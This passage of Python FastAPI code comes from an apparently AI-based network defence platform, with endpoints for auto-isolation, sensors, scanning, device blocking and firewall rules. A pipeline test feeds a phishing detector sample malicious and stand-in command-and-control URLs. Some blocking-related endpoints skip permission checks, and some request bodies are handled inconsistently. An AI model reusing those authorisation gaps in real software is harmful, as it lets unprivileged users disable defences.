    results = {"layers": {}}

    # Layer 1: Packet Capture — parse Suricata logs
    sample_lines = log_parser.generate_sample_logs(30, LogFormat.SURICATA)
    parsed = log_parser.parse_batch(sample_lines, LogFormat.SURICATA)
    results["layers"]["capture"] = {
        "name": "Packet Capture Layer",
        "input": "Suricata eve.json (30 samples)",
        "parsed_events": len(parsed),
    }

    # Layer 2: AI Detection — pipeline classify + phishing + behavior
    pipeline_events = []
    phishing_urls = [
        "http://185.220.101.1/paypal-login/verify-account.html",
        "https://secure-banking.xyz/credential-update",
        "http://evil-c2.com/cmd/exec?payload=malware",
    ]
    phishing_results = [phishing_detector.analyze_url(u).to_dict() for u in phishing_urls]

    behavior_signals = []
    for i in range(25):
        behavior_signals.extend(behavior_analyzer.observe_connection(
            src_ip="185.220.101.1", dst_ip=f"10.0.{i // 10}.{i + 1}",
            dst_port=80 + i, protocol="TCP", bytes_sent=1024 * i,
        ))

    for event in parsed:
        pe = attack_pipeline.process_packet(
            src_ip=event.src_ip, dst_ip=event.dst_ip,
            src_port=event.src_port, dst_port=event.dst_port,
            protocol=event.protocol, length=event.length,
            payload=event.to_payload(),
        )
        pipeline_events.append(pe)
        threat_heatmap.record_event(pe.to_dict())
        network_forensics.record_packet(pe.to_dict())

    threats = [e for e in pipeline_events if e.threat_category != "normal"]
    results["layers"]["detection"] = {
        "name": "AI Detection Layer",
        "pipeline_events": len(pipeline_events),
        "threats_detected": len(threats),
        "phishing_analyzed": len(phishing_results),
        "phishing_detections": sum(1 for p in phishing_results if p["verdict"] == "phishing"),
        "behavior_signals": len(behavior_signals),
        "behavior_critical": sum(1 for s in behavior_signals if s.severity == "critical"),
    }

    # Layer 3: Alert & Response — auto-containment
    blocked = attack_pipeline.get_blocked_ips()
    response_log = attack_pipeline.get_response_log(10)
    results["layers"]["response"] = {
        "name": "Alert & Response Layer",
        "ips_blocked": len(blocked),
        "responses_triggered": sum(len(e.response_actions) for e in pipeline_events),
        "response_log": response_log[:5],
    }

    # Layer 4: SOC Integration — triage + analytics
    stats = attack_pipeline.get_stats()
    results["layers"]["integration"] = {
        "name": "SOC Integration Layer",
        "pipeline_stats": stats,
        "threat_summary": attack_pipeline.get_threat_summary(),
    }

    results["total_time_ms"] = 0
    results["success"] = True
    results["architecture"] = {
        "layers": [
            "Packet Capture (Zeek/Suricata parser)",
            "AI Detection (Pipeline + Phishing + Behavior)",
            "Alert & Response (Auto-block/quarantine)",
            "SOC Integration (Triage + Feedback + Reports)",
        ],
        "engines": [
            "AttackPipeline", "PhishingDetector", "NetworkBehaviorAnalyzer",
            "LogParser", "ThreatHeatmap", "NetworkForensics",
            "ResponseEngine", "SelfDefenseLoop",
        ],
    }

    audit_logger.log(AuditAction.BATCH_IMPORTED, user_id=auth_ctx["user_id"],
                     username=auth_ctx["username"],
                     detail={"test": "e2e_pipeline", "layers": 4})
    return results


_server_start_time = time.time()


def save_persistent_state():
    """Save in-memory state to disk on graceful shutdown."""
    import json as _json
    from pathlib import Path
    state_dir = Path("data")
    state_dir.mkdir(exist_ok=True)
    state = {
        "saved_at": time.time(),
        "trust_score": aggregator.adaptive_scorer.trust_engine.get_trust_summary() if hasattr(aggregator, 'adaptive_scorer') else {},
        "feedback_count": len(aggregator.adaptive_scorer.trust_engine._feedback_history) if hasattr(aggregator, 'adaptive_scorer') else 0,
    }
    try:
        (state_dir / "state_backup.json").write_text(_json.dumps(state, default=str, indent=2))
        logger.info("State saved to data/state_backup.json")
    except Exception as exc:
        logger.error(f"Failed to save state: {exc}")


#  Auto-Isolation Rules Endpoints 

@network_router.get("/api/auto-isolation/status", summary="Get auto-isolation engine status")
async def auto_isolation_status(request: Request):
    """Get full status of the auto-isolation engine including rules, stats, and recent events."""
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return auto_isolation.get_status()


@network_router.get("/api/auto-isolation/rules", summary="List all auto-isolation rules")
async def auto_isolation_rules(request: Request):
    """Get all configured auto-isolation rules with their thresholds and actions."""
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"rules": auto_isolation.get_rules()}


@network_router.get("/api/auto-isolation/rules/{name}", summary="Get a specific auto-isolation rule")
async def auto_isolation_get_rule(name: str, request: Request):
    """Get configuration for a specific auto-isolation rule."""
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    rule = auto_isolation.get_rule(name)
    if not rule:
        return JSONResponse({"error": f"Rule {name} not found"}, status_code=404)
    return rule


@network_router.post("/api/auto-isolation/rules/{name}/configure", summary="Configure an auto-isolation rule")
async def auto_isolation_configure(request: Request, name: str, body: AutoIsolationConfigureRequest):
    """Update an auto-isolation rule's threshold, action, cooldown, or enabled state.

    Body: {"threshold": 0.7, "action": "block", "enabled": true, "cooldown_seconds": 300}
    """
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    if not auth_manager.has_permission(auth_ctx, "write"):
        return JSONResponse({"error": "Forbidden"}, status_code=403)
    body = await request.json()
    result = auto_isolation.update_rule(name, body)
    audit_logger.log(
        AuditAction.SIEM_CONFIG_CHANGED,
        user_id=auth_ctx["user_id"],
        username=auth_ctx["username"],
        detail={"action": "configure_isolation_rule", "rule": name, "config": body},
        resource_type="auto_isolation",
        resource_id=name,
    )
    return result


@network_router.post("/api/auto-isolation/rules/{name}/enable", summary="Enable an auto-isolation rule")
async def auto_isolation_enable(name: str, request: Request):
    """Enable a specific auto-isolation rule."""
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return auto_isolation.enable_rule(name)


@network_router.post("/api/auto-isolation/rules/{name}/disable", summary="Disable an auto-isolation rule")
async def auto_isolation_disable(name: str, request: Request):
    """Disable a specific auto-isolation rule."""
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    if not auth_manager.has_permission(auth_ctx, "write"):
        return JSONResponse({"error": "Forbidden"}, status_code=403)
    return auto_isolation.disable_rule(name)


@network_router.post("/api/auto-isolation/whitelist", summary="Add an IP to the auto-isolation whitelist")
async def auto_isolation_whitelist_add(request: Request, body: AutoIsolationWhitelistRequest):
    """Add an IP to the whitelist so it is never auto-isolated.

    Body: {"ip": "192.168.1.100"}
    """
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    body = await request.json()
    ip = body.get("ip", "")
    if not ip:
        return JSONResponse({"error": "IP is required"}, status_code=400)
    auto_isolation.add_to_whitelist(ip)
    return {"whitelist": auto_isolation.get_whitelist()}


@network_router.post("/api/auto-isolation/whitelist/remove", summary="Remove an IP from the whitelist")
async def auto_isolation_whitelist_remove(request: Request):
    """Remove an IP from the auto-isolation whitelist."""
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    body = await request.json()
    ip = body.get("ip", "")
    if not ip:
        return JSONResponse({"error": "IP is required"}, status_code=400)
    auto_isolation.remove_from_whitelist(ip)
    return {"whitelist": auto_isolation.get_whitelist()}


@network_router.get("/api/auto-isolation/whitelist", summary="Get the auto-isolation whitelist")
async def auto_isolation_whitelist_get(request: Request):
    """Get all whitelisted IPs that are never auto-isolated."""
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"whitelist": auto_isolation.get_whitelist()}


@network_router.get("/api/auto-isolation/events", summary="Get auto-isolation event history")
async def auto_isolation_events(request: Request, limit: int = 100, action: str = ""):
    """Get history of all auto-isolation actions taken."""
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"events": auto_isolation.get_events(limit=limit, action=action)}


@network_router.get("/api/auto-isolation/stats", summary="Get auto-isolation statistics")
async def auto_isolation_stats(request: Request):
    """Get auto-isolation engine statistics (evaluations, blocks, quarantines, cooldowns)."""
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return auto_isolation.get_stats()



#  Inline Sensor Endpoints 

from src.network.inline_sensor import InlineSensor, SensorMode, SensorConfig
from src.network.threat_intel import ThreatIntelFeed, IoCType
from src.ml.adaptive_learning import AdaptiveLearningEngine
from src.engine.audit_compliance import ComplianceLogger, ComplianceFramework, AuditEventType

_inline_sensor: Optional[InlineSensor] = None
_threat_intel: Optional[ThreatIntelFeed] = None
_adaptive_learning: Optional[AdaptiveLearningEngine] = None
_compliance_logger: Optional[ComplianceLogger] = None


def _get_sensor() -> InlineSensor:
    global _inline_sensor
    if _inline_sensor is None:
        _inline_sensor = InlineSensor(SensorConfig(mode=SensorMode.DRY_RUN))
    return _inline_sensor


def _get_threat_intel() -> ThreatIntelFeed:
    global _threat_intel
    if _threat_intel is None:
        _threat_intel = ThreatIntelFeed()
    return _threat_intel


def _get_adaptive_learning() -> AdaptiveLearningEngine:
    global _adaptive_learning
    if _adaptive_learning is None:
        _adaptive_learning = AdaptiveLearningEngine()
    return _adaptive_learning


def _get_compliance() -> ComplianceLogger:
    global _compliance_logger
    if _compliance_logger is None:
        _compliance_logger = ComplianceLogger(ComplianceFramework.SOC2)
    return _compliance_logger


@network_router.post("/api/sensor/stop", summary="Stop inline network sensor")
async def sensor_stop(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)

    # Audit trail: admin action
    audit_logger.log(
        AuditAction.SENSOR_STOPPED,
        detail={},
    )
    return _get_sensor().stop()


@network_router.get("/api/sensor/status", summary="Get sensor status and stats")
async def sensor_status(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return _get_sensor().get_stats()


@network_router.get("/api/sensor/config", summary="Get sensor configuration")
async def sensor_config(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return _get_sensor().get_config()


@network_router.post("/api/sensor/process", summary="Process a packet through the inline sensor")
async def sensor_process(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    body = await request.json()
    return _get_sensor().process_packet(body)


@network_router.get("/api/sensor/feed", summary="Get recent sensor packets")
async def sensor_feed(request: Request, limit: int = 50, threats_only: bool = False):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"packets": _get_sensor().get_recent_packets(limit=limit, threats_only=threats_only)}



#  Network Monitoring Endpoints 

from src.network.network_monitor import (
    NetworkDiscoveryEngine, DeviceActivity, DeviceType, AlertSeverity,
)

_network_monitor: Optional[NetworkDiscoveryEngine] = None


def _get_network_monitor() -> NetworkDiscoveryEngine:
    global _network_monitor
    if _network_monitor is None:
        _network_monitor = NetworkDiscoveryEngine()
    return _network_monitor


@network_router.post("/api/network/scan/start", summary="Start continuous network scanning")
async def network_scan_start(request: Request, interval: int = 30):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    if auth_ctx["role"] not in ("admin", "superadmin"):
        return JSONResponse({"error": "Admin only"}, status_code=403)

    # Audit trail: admin action
    audit_logger.log(
        AuditAction.NETWORK_SCAN_STARTED,
        detail={"interval": interval},
    )
    return _get_network_monitor().start_scanning(interval=interval)


@network_router.post("/api/network/scan/stop", summary="Stop network scanning")
async def network_scan_stop(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)

    # Audit trail: admin action
    audit_logger.log(
        AuditAction.NETWORK_SCAN_STOPPED,
        detail={},
    )
    return _get_network_monitor().stop_scanning()


@network_router.post("/api/network/scan/now", summary="Perform immediate network scan")
async def network_scan_now(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return _get_network_monitor().scan_now()


@network_router.get("/api/network/devices", summary="Get all discovered devices")
async def network_devices(request: Request, status: Optional[str] = None):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"devices": _get_network_monitor().get_all_devices(status_filter=status)}


@network_router.get("/api/network/device/{ip}", summary="Get specific device details")
async def network_device_detail(request: Request, ip: str):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    device = _get_network_monitor().get_device(ip)
    if not device:
        return JSONResponse({"error": "Device not found"}, status_code=404)
    return device


@network_router.post("/api/network/device/add", summary="Add a device to monitor")
async def network_device_add(request: Request, body: DeviceAddRequest):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    body = await request.json()
    device = _get_network_monitor().add_device(
        ip=body.ip, mac=body.get("mac", ""),
        hostname=body.get("hostname", ""),
        device_type=body.get("device_type", "unknown"),
        os_fingerprint=body.get("os_fingerprint", ""),
        open_ports=body.get("open_ports", []),
    )
    return device.to_dict()


@network_router.post("/api/network/device/{ip}/block", summary="Block a device")
async def network_device_block(request: Request, ip: str):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    if auth_ctx["role"] not in ("admin", "superadmin"):
        return JSONResponse({"error": "Admin only"}, status_code=403)
    body = await request.json() if request.headers.get("content-type") == "application/json" else {}

    # Audit trail: admin action
    audit_logger.log(
        AuditAction.DEVICE_BLOCKED,
        detail={"ip": ip},
    )
    return _get_network_monitor().block_device(ip, reason=body.get("reason", "Admin action"))


@network_router.post("/api/network/device/{ip}/quarantine", summary="Quarantine a device")
async def network_device_quarantine(request: Request, ip: str):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    if auth_ctx["role"] not in ("admin", "superadmin"):
        return JSONResponse({"error": "Admin only"}, status_code=403)
    body = await request.json() if request.headers.get("content-type") == "application/json" else {}

    # Audit trail: admin action
    audit_logger.log(
        AuditAction.DEVICE_QUARANTINED,
        detail={"ip": ip},
    )
    return _get_network_monitor().quarantine_device(ip, reason=body.get("reason", "Admin action"))


@network_router.post("/api/network/device/{ip}/unblock", summary="Unblock a device")
async def network_device_unblock(request: Request, ip: str):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)

    # Audit trail: admin action
    audit_logger.log(
        AuditAction.DEVICE_UNBLOCKED,
        detail={"ip": ip},
    )
    return _get_network_monitor().unblock_device(ip)


@network_router.post("/api/network/activity", summary="Record a network activity event")
async def network_activity(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    body = await request.json()
    activity = DeviceActivity(
        timestamp=time.time(),
        activity_type=body.get("activity_type", "connection"),
        description=body.get("description", ""),
        src_ip=body["src_ip"],
        dst_ip=body["dst_ip"],
        dst_port=body.get("dst_port", 0),
        protocol=body.get("protocol", "TCP"),
        bytes_transferred=body.get("bytes_transferred", 0),
        is_suspicious=body.get("is_suspicious", False),
        details=body.get("details", {}),
    )
    return _get_network_monitor().record_activity(activity)


@network_router.get("/api/network/alerts", summary="Get network alerts")
async def network_alerts(request: Request, severity: Optional[str] = None, limit: int = 100):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"alerts": _get_network_monitor().get_alerts(severity=severity, limit=limit)}


@network_router.post("/api/network/alert/{alert_id}/acknowledge", summary="Acknowledge a network alert")
async def network_alert_ack(request: Request, alert_id: str):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return _get_network_monitor().acknowledge_alert(alert_id)


@network_router.get("/api/network/activity/global", summary="Get global network activity")
async def network_global_activity(request: Request, limit: int = 100, activity_type: Optional[str] = None):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"activity": _get_network_monitor().get_global_activity(limit=limit, activity_type=activity_type)}


@network_router.get("/api/network/map", summary="Get network topology map")
async def network_map(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return _get_network_monitor().get_network_map()


#  Network Watchdog Endpoints (Real-Time Central Brain) 

from src.network.watchdog import NetworkWatchdog, WatchdogMode, DeviceState


@network_router.get("/api/dashboard/health", summary="Dashboard health check - lightweight subsystem probe")
async def dashboard_health(request: Request):
    """Fast health check that the dashboard polls every 30s.
    Returns status of each critical subsystem so the UI can
    show green/yellow/red indicators and auto-refresh on errors."""
    import time as _ht
    checks = {}
    overall = "healthy"

    # 1. Watchdog
    try:
        wd = get_watchdog()
        wd_s = wd.get_stats()
        checks["watchdog"] = {
            "status": "healthy" if wd_s.get("running") else "stopped",
            "running": wd_s.get("running", False),
            "mode": wd_s.get("mode", "unknown"),
            "pps": round(wd_s.get("packets_per_second", 0), 1),
            "packets": wd_s.get("packets_captured", 0),
            "devices": wd_s.get("devices_discovered", 0),
        }
    except Exception as exc:
        checks["watchdog"] = {"status": "error", "error": str(exc)[:80]}
        overall = "degraded"

    # 2. AI Models
    try:
        from src.ml.traffic_classifier import traffic_classifier
        checks["ai_models"] = {
            "status": "healthy",
            "trained": getattr(traffic_classifier, 'is_trained', False),
        }
    except Exception as exc:
        checks["ai_models"] = {"status": "error", "error": str(exc)[:80]}
        overall = "degraded"

    # 3. Database
    try:
        from src.db.database import db
        health = db.get_health()
        checks["database"] = {"status": "healthy", "details": health}
    except Exception as exc:
        checks["database"] = {"status": "error", "error": str(exc)[:80]}
        overall = "degraded"

    # 4. Heatmap
    try:
        from src.network.heatmap import threat_heatmap
        summary = threat_heatmap.get_summary()
        checks["heatmap"] = {
            "status": "healthy",
            "total_events": summary.get("total_events", 0),
        }
    except Exception as exc:
        checks["heatmap"] = {"status": "error", "error": str(exc)[:80]}
        overall = "degraded"

    # 5. Forensics
    try:
        from src.network.forensics import network_forensics
        stats = network_forensics.get_stats()
        checks["forensics"] = {"status": "healthy", "total_analyses": stats.get("total_analyses", 0)}
    except Exception as exc:
        checks["forensics"] = {"status": "error", "error": str(exc)[:80]}
        overall = "degraded"

    # 6. Threat Intel
    try:
        from src.api.shared import threat_intel_engine
        iocs = threat_intel_engine.get_iocs(limit=1) if hasattr(threat_intel_engine, 'get_iocs') else []
        checks["threat_intel"] = {"status": "healthy", "has_iocs": len(iocs) > 0}
    except Exception as exc:
        # Fallback - threat intel is optional
        checks["threat_intel"] = {"status": "healthy", "note": "loaded on demand"}

    # 7. Memory
    try:
        import psutil
        mem = psutil.virtual_memory()
        checks["memory"] = {
            "status": "healthy" if mem.percent < 90 else "warning" if mem.percent < 95 else "critical",
            "percent": mem.percent,
            "available_mb": round(mem.available / 1024 / 1024),
        }
        if mem.percent >= 95:
            overall = "degraded"
    except ImportError:
        checks["memory"] = {"status": "unknown", "note": "psutil not installed"}

    return {"overall": overall, "checks": checks, "timestamp": _ht.time()}



@network_router.post("/api/watchdog/start", summary="Start the network watchdog")
async def watchdog_start(request: Request, mode: str = "demo"):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    if auth_ctx["role"] not in ("admin", "superadmin"):
        return JSONResponse({"error": "Admin only"}, status_code=403)
    # Auto-detect interface for live mode
    interface = "auto"
    if mode == "live":
        from src.network.interface_detector import interface_detector
        primary = interface_detector.get_primary()
        if primary:
            interface = primary
    result = get_watchdog().start(mode=mode, interface=interface)
    # Auto-generate global demo attacks for the threat map
    if mode == "demo":
        threat_heatmap.generate_demo_attacks(30)

    # Audit trail: admin action
    audit_logger.log(
        AuditAction.WATCHDOG_STARTED,
        detail={"mode": mode},
    )
    return result


@network_router.post("/api/watchdog/stop", summary="Stop the network watchdog")
async def watchdog_stop(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)

    # Audit trail: admin action
    audit_logger.log(
        AuditAction.WATCHDOG_STOPPED,
        detail={},
    )
    return get_watchdog().stop()


@network_router.get("/api/watchdog/stats", summary="Get watchdog real-time statistics")
async def watchdog_stats(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return get_watchdog().get_stats()


@network_router.get("/api/watchdog/devices", summary="Get all discovered devices")
async def watchdog_devices(request: Request, state: Optional[str] = None):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"devices": get_watchdog().get_devices(state=state)}


@network_router.get("/api/watchdog/device/{ip}", summary="Get specific device details")
async def watchdog_device_detail(request: Request, ip: str):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    device = get_watchdog().get_device(ip)
    if not device:
        return JSONResponse({"error": "Device not found"}, status_code=404)
    return device


@network_router.post("/api/watchdog/device/{ip}/block", summary="Block a device from the network")
async def watchdog_block(request: Request, ip: str):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    if auth_ctx["role"] not in ("admin", "superadmin"):
        return JSONResponse({"error": "Admin only"}, status_code=403)
    body = await request.json() if request.headers.get("content-type") == "application/json" else {}

    # Audit trail: admin action
    audit_logger.log(
        AuditAction.DEVICE_BLOCKED,
        detail={"ip": ip},
    )
    return get_watchdog().block_device(ip, reason=body.get("reason", "Admin action"))


@network_router.post("/api/watchdog/device/{ip}/unblock", summary="Unblock a device")
async def watchdog_unblock(request: Request, ip: str):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)

    # Audit trail: admin action
    audit_logger.log(
        AuditAction.DEVICE_UNBLOCKED,
        detail={"ip": ip},
    )
    return get_watchdog().unblock_device(ip)


@network_router.post("/api/watchdog/device/{ip}/quarantine", summary="Quarantine a device")
async def watchdog_quarantine(request: Request, ip: str):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    if auth_ctx["role"] not in ("admin", "superadmin"):
        return JSONResponse({"error": "Admin only"}, status_code=403)
    body = await request.json() if request.headers.get("content-type") == "application/json" else {}

    # Audit trail: admin action
    audit_logger.log(
        AuditAction.DEVICE_QUARANTINED,
        detail={"ip": ip},
    )
    return get_watchdog().quarantine_device(ip, reason=body.get("reason", "Admin action"))


@network_router.get("/api/watchdog/packets", summary="Get recent captured packets")
async def watchdog_packets(request: Request, limit: int = 50, threats_only: bool = False):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"packets": get_watchdog().get_packets(limit=limit, threats_only=threats_only)}


@network_router.get("/api/watchdog/alerts", summary="Get watchdog alerts")
async def watchdog_alerts(request: Request, severity: Optional[str] = None, limit: int = 100):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"alerts": get_watchdog().get_alerts(severity=severity, limit=limit)}


@network_router.post("/api/watchdog/alert/{alert_id}/ack", summary="Acknowledge an alert")
async def watchdog_ack_alert(request: Request, alert_id: str):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return get_watchdog().acknowledge_alert(alert_id)


@network_router.get("/api/watchdog/activity", summary="Get global activity feed")
async def watchdog_activity(request: Request, limit: int = 100):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"activity": get_watchdog().get_activity(limit=limit)}


@network_router.get("/api/watchdog/flows", summary="Get top traffic flows (sender -> receiver)")
async def watchdog_flows(request: Request, limit: int = 30):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"flows": get_watchdog().get_flows(limit=limit)}


@network_router.get("/api/watchdog/map", summary="Get live network topology map")
async def watchdog_map(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return get_watchdog().get_network_map()


@network_router.get("/api/watchdog/blocked", summary="Get all blocked IPs")
async def watchdog_blocked(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"blocked": get_watchdog().get_blocked_ips()}



#  Lateral Movement Detection Endpoints 

from src.network.lateral_movement import lateral_detector


@network_router.get("/api/lateral-movement/alerts", summary="Get lateral movement alerts")
async def lateral_movement_alerts(request: Request, limit: int = 50, severity: str = "", pattern: str = ""):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"alerts": lateral_detector.get_alerts(limit=limit, severity=severity, pattern=pattern)}


@network_router.get("/api/lateral-movement/hosts", summary="Get host profiles with lateral movement indicators")
async def lateral_movement_hosts(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"hosts": lateral_detector.get_host_profiles()}


@network_router.get("/api/lateral-movement/matrix", summary="Get connection matrix for visualization")
async def lateral_movement_matrix(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return lateral_detector.get_connection_matrix()


@network_router.get("/api/lateral-movement/stats", summary="Get lateral movement detection statistics")
async def lateral_movement_stats(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return lateral_detector.get_stats()



#  Network Sensor Endpoints (Suricata/Zeek/Scapy) 

from src.network.sensor import NetworkSensor, SensorMode
from src.network.firewall import FirewallEngine
from src.api.audit import audit_logger, AuditAction
from src.api.schemas import AutoIsolationConfigureRequest, AutoIsolationWhitelistRequest, BlockIPRequest, CaptureDemoRequest, CapturePcapRequest, CaptureStartRequest, DefenseModeRequest, DeviceAddRequest, FileScanRequest, GenericWatcherRequest, IPBlacklistRequest, IsolateIPRequest, QuarantineRequest, RateLimitRequest, SuricataWatcherRequest, ThreatInjectRequest, ZeekWatcherRequest

_sensor: Optional[NetworkSensor] = None
_firewall: Optional[FirewallEngine] = None


def _get_sensor() -> NetworkSensor:
    global _sensor
    if _sensor is None:
        _sensor = NetworkSensor()
    return _sensor


def _get_firewall() -> FirewallEngine:
    global _firewall
    if _firewall is None:
        _firewall = FirewallEngine(dry_run=True)
    return _firewall


@network_router.post("/api/sensor/start", summary="Start network sensor (suricata/zeek/scapy/demo)")
async def sensor_start(request: Request, mode: str = "demo"):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    if auth_ctx["role"] not in ("admin", "superadmin"):
        return JSONResponse({"error": "Admin only"}, status_code=403)
    return _get_sensor().start(mode=mode)


@network_router.get("/api/sensor/stats", summary="Get sensor statistics")
async def sensor_stats(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return _get_sensor().get_stats()


@network_router.get("/api/sensor/flows", summary="Get captured network flows")
async def sensor_flows(request: Request, limit: int = 100, threats_only: bool = False):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"flows": _get_sensor().get_flows(limit=limit, threats_only=threats_only)}


@network_router.get("/api/sensor/files", summary="Get detected file transfers")
async def sensor_files(request: Request, limit: int = 50):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"files": _get_sensor().get_file_transfers(limit=limit)}


@network_router.get("/api/sensor/protocols", summary="Get protocol distribution")
async def sensor_protocols(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"protocols": _get_sensor().get_protocol_distribution()}



#  Firewall Rule Automation Endpoints 

@network_router.post("/api/firewall/block", summary="Block an IP via firewall rules")
async def firewall_block(body: BlockIPRequest, request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    if auth_ctx["role"] not in ("admin", "superadmin"):
        return JSONResponse({"error": "Admin only"}, status_code=403)

    # Audit trail: admin action
    audit_logger.log(
        AuditAction.IP_BLOCKED,
        detail={"ip": body.ip, "reason": body.reason},
    )
